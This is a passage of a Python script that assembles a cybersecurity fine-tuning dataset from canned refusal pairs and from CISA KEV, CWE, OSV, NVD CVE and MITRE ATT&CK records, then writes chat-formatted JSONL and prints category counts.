         "I can't help create malware. For improving your defenses against evasion, I can help with: understanding common evasion techniques for better detection, configuring behavioral-based detection, implementing EDR solutions, writing custom detection rules, or conducting authorized security testing."),

        ("How do I conduct a man-in-the-middle attack?",
         "I can't provide attack instructions. For defending against MITM attacks, I can help with: implementing certificate pinning, configuring HSTS, deploying mutual TLS, detecting ARP spoofing, setting up network monitoring for MITM indicators, or educating users about certificate warnings."),
    ]
    return [{"instruction": q, "response": a, "category": "refusal"} for q, a in pairs]


def build_cisa_kev_qa(max_count: int = 500) -> List[Dict]:
    """Convert CISA KEV catalog entries to Q&A pairs."""
    kev_file = RAW_DIR / "cisa" / "cisa_kev.txt"
    if not kev_file.exists():
        print("  ⚠️  CISA KEV data not found — skipping")
        return []
    raw_json = RAW_DIR / "cisa" / "kev_raw.json"
    if not raw_json.exists():
        print("  ⚠️  CISA KEV JSON not found — skipping")
        return []
    import json as _json
    data = _json.loads(raw_json.read_text())
    vulns = data.get("vulnerabilities", [])
    pairs = []
    for v in vulns:
        cve  = v.get("cveID", "")
        name = v.get("vulnerabilityName", "")
        desc = v.get("shortDescription", "").strip()
        action = v.get("requiredAction", "").strip()
        product = v.get("product", "")
        vendor  = v.get("vendorProject", "")
        added   = v.get("dateAdded", "")
        if not (cve and desc and len(desc) > 50):
            continue
        q = f"Why is {cve} ({name}) on the CISA Known Exploited Vulnerabilities catalog?"
        a = (f"{cve} ({name}) affects {vendor} {product} and was added to CISA's KEV catalog on {added} "
             f"because it is actively exploited in the wild. {desc}")
        if action:
            a += f" Required action: {action}"
        if len(a) > 700:
            a = a[:700]
        pairs.append({"instruction": q, "response": a, "category": "cisa_kev"})
    random.seed(99)
    if len(pairs) > max_count:
        pairs = random.sample(pairs, max_count)
    return pairs


def build_cwe_qa(max_count: int = 400) -> List[Dict]:
    """Convert CWE entries to Q&A pairs."""
    cwe_file = RAW_DIR / "cwe" / "cwe_descriptions.txt"
    if not cwe_file.exists():
        print("  ⚠️  CWE data not found — skipping")
        return []
    raw_text = cwe_file.read_text(errors="replace")
    blocks = raw_text.split("\n\n---\n\n")
    pairs = []
    for block in blocks:
        lines = block.strip().splitlines()
        if not lines:
            continue
        header = lines[0]  # e.g. "CWE-89: SQL Injection"
        body   = "\n".join(lines[1:]).strip()
        if not header.startswith("CWE-") or len(body) < 80:
            continue
        cwe_id = header.split(":")[0].strip()
        name   = header.split(":", 1)[1].strip() if ":" in header else header
        q = f"Explain {cwe_id} ({name}) and how to prevent it."
        a = body[:700].strip()
        if len(a) < 80:
            continue
        pairs.append({"instruction": q, "response": a, "category": "cwe"})
    random.seed(77)
    if len(pairs) > max_count:
        pairs = random.sample(pairs, max_count)
    return pairs


def build_osv_qa(max_count: int = 300) -> List[Dict]:
    """Convert OSV vulnerability entries to Q&A pairs."""
    osv_file = RAW_DIR / "osv" / "osv_vulns.txt"
    if not osv_file.exists():
        print("  ⚠️  OSV data not found — skipping")
        return []
    raw_text = osv_file.read_text(errors="replace")
    blocks = raw_text.split("\n\n---\n\n")
    pairs = []
    for block in blocks:
        lines = block.strip().splitlines()
        if not lines:
            continue
        header = lines[0]  # e.g. "GHSA-xxxx (PyPI): summary"
        body   = "\n".join(lines[1:]).strip()
        if len(body) < 80:
            continue
        parts = header.split(":", 1)
        vid  = parts[0].strip()
        summ = parts[1].strip() if len(parts) > 1 else ""
        if not summ:
            continue
        q = f"What is the security impact of {vid} and how should it be remediated?"
        a = f"{vid}: {summ}\n\n{body[:600].strip()}"
        pairs.append({"instruction": q, "response": a, "category": "osv"})
    random.seed(55)
    if len(pairs) > max_count:
        pairs = random.sample(pairs, max_count)
    return pairs


def build_cve_qa(max_count: int = 2000) -> List[Dict]:
    """Convert NVD CVEs to Q&A — limited count for balance."""
    nvd_file = RAW_DIR / "nvd" / "cve_descriptions.jsonl"
    if not nvd_file.exists():
        print("  ⚠️  NVD data not found — skipping CVE Q&A")
        return []

    pairs = []
    with open(nvd_file) as f:
        for line in f:
            try:
                cve = json.loads(line)
                desc = cve.get("description", "")
                if len(desc) < 100 or len(desc) > 500:
                    continue  # Skip too short or too long

                q = f"Explain {cve['id']} and its security impact."
                a = f"{cve['id']}"
                if cve.get("cvss_score"):
                    a += f" has a CVSS score of {cve['cvss_score']} ({cve.get('cvss_severity', '')})."
                a += f" {desc}"
                if cve.get("products"):
                    a += f" Affected products: {', '.join(cve['products'][:3])}."

                # Keep responses concise
                if len(a) > 800:
                    a = a[:800]

                pairs.append({"instruction": q, "response": a, "category": "cve"})
            except (json.JSONDecodeError, KeyError):
                continue

    if len(pairs) > max_count:
        random.seed(42)
        pairs = random.sample(pairs, max_count)

    return pairs


def build_mitre_qa() -> List[Dict]:
    """MITRE ATT&CK as Q&A."""
    mitre_file = RAW_DIR / "mitre" / "attack_techniques.jsonl"
    if not mitre_file.exists():
        print("  ⚠️  MITRE data not found — skipping")
        return []

    pairs = []
    with open(mitre_file) as f:
        for line in f:
            try:
                item = json.loads(line)
                if item.get("type") == "technique" and item.get("description"):
                    desc = item["description"][:600]  # Cap length
                    pairs.append({
                        "instruction": f"What is MITRE ATT&CK technique {item['id']} ({item['name']})?",
                        "response": f"{item['id']} ({item['name']}): {desc}",
                        "category": "mitre"
                    })
            except (json.JSONDecodeError, KeyError):
                continue

    return pairs


def format_conversation(system: str, instruction: str, response: str) -> str:
    return f"<|system|>{system}<|end|><|user|>{instruction}<|end|><|assistant|>{response}<|end|>"


def main():
    SFT_DIR.mkdir(parents=True, exist_ok=True)
    output_file = SFT_DIR / "cybersec_sft_v3.jsonl"

    print("=" * 60)
    print("  CyberLLM — Building SFT Dataset v3 (Expanded)")
    print("=" * 60)

    all_pairs = []

    seed = build_seed_qa()
    print(f"  ✅ Seed Q&A: {len(seed)} pairs")

    # Repeat seed data 5x to increase its weight (these are highest quality)
    seed_expanded = seed * 5
    all_pairs.extend(seed_expanded)
    print(f"  ✅ Seed expanded 5x: {len(seed_expanded)} total")

    refusals = build_refusal_data()
    # Repeat refusals 10x — critical for safety behavior
    refusals_expanded = refusals * 10
    all_pairs.extend(refusals_expanded)
    print(f"  ✅ Refusal data: {len(refusals)} unique × 10 = {len(refusals_expanded)}")

    cve_qa = build_cve_qa(max_count=2000)
    all_pairs.extend(cve_qa)
    print(f"  ✅ CVE Q&A: {len(cve_qa)} pairs")

    mitre_qa = build_mitre_qa()
    all_pairs.extend(mitre_qa)
    print(f"  ✅ MITRE Q&A: {len(mitre_qa)} pairs")

    cisa_qa = build_cisa_kev_qa(max_count=500)
    all_pairs.extend(cisa_qa)
    print(f"  ✅ CISA KEV Q&A: {len(cisa_qa)} pairs")

    cwe_qa = build_cwe_qa(max_count=400)
    all_pairs.extend(cwe_qa)
    print(f"  ✅ CWE Q&A: {len(cwe_qa)} pairs")

    osv_qa = build_osv_qa(max_count=300)
    all_pairs.extend(osv_qa)
    print(f"  ✅ OSV Q&A: {len(osv_qa)} pairs")

    random.seed(42)
    random.shuffle(all_pairs)

    with open(output_file, "w") as f:
        for pair in all_pairs:
            record = {
                "text": format_conversation(SYSTEM_PROMPT, pair["instruction"], pair["response"]),
                "instruction": pair["instruction"],
                "response": pair["response"],
                "category": pair.get("category", "general"),
            }
            f.write(json.dumps(record) + "\n")

    print(f"\n  📦 Total: {len(all_pairs):,} instruction-response pairs")
    print(f"  Saved: {output_file}")

    from collections import Counter
    cats = Counter(p["category"] for p in all_pairs)
    print(f"\n  Category balance:")
    for cat, count in cats.most_common():
        pct = count / len(all_pairs) * 100
        print(f"    {cat:<12} {count:>5} ({pct:.0f}%)")

    print(f"\n  ✅ Run SFT with:")
    print(f"  PYTORCH_MPS_HIGH_WATERMARK_RATIO=0.0 python training/sft.py --data data/sft/cybersec_sft_v3.jsonl --max-len 256 --batch-size 1 --grad-accum 16")


if __name__ == "__main__":
    main()
